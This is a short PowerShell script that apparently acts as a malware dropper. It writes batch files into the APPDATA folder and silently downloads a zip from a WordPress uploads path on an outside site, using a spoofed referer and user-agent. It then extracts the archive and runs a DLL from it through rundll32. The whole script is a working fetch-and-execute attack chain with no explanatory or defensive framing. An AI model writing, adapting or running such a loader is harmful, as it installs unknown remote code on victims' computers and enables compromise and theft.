# Define the target path and file names
$targetPath = $env:APPDATA
$mainBatchFile = Join-Path $targetPath "Main.bat"
$downloadBatchFile = Join-Path $targetPath "DownloadAndExtract.bat"
$runAppBatchFile = Join-Path $targetPath "RunApp.bat"

# Create the shortened Main.bat
Set-Content -Path $mainBatchFile -Value @"
@echo off
call "%appdata%\DownloadAndExtract.bat"
call "%appdata%\RunApp.bat"
"@

# Create the shortened DownloadAndExtract.bat
Set-Content -Path $downloadBatchFile -Value @"
@echo off
set "zipUrl=https://technoarteng.com/wp-content/uploads/2023/11/rut.zip"
set "downloadPath=%appdata%\MyDownload"
set "zipPath=%downloadPath%\App.zip"
set "extractPath=%downloadPath%\Extracted"
mkdir "%downloadPath%" 2>nul
curl -L -o "%zipPath%" --referer "https://technoarteng.com" --user-agent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36" --silent "%zipUrl%"
if not exist "%zipPath%" exit /b 1
powershell -Command "if (Test-Path '%extractPath%') { ri '%extractPath%' -Recurse -Force }; Expand-Archive '%zipPath%' -DestinationPath '%extractPath%' -Force"
"@

# Create the shortened RunApp.bat
Set-Content -Path $runAppBatchFile -Value @"
@echo off
cd /d "%APPDATA%\MyDownload\Extracted"
start "" rundll32.exe check.dll,Py_Main
exit /b
"@

# Small delay then run
ping 127.0.0.1 -n 3 >nul
& "$env:APPDATA\Main.bat"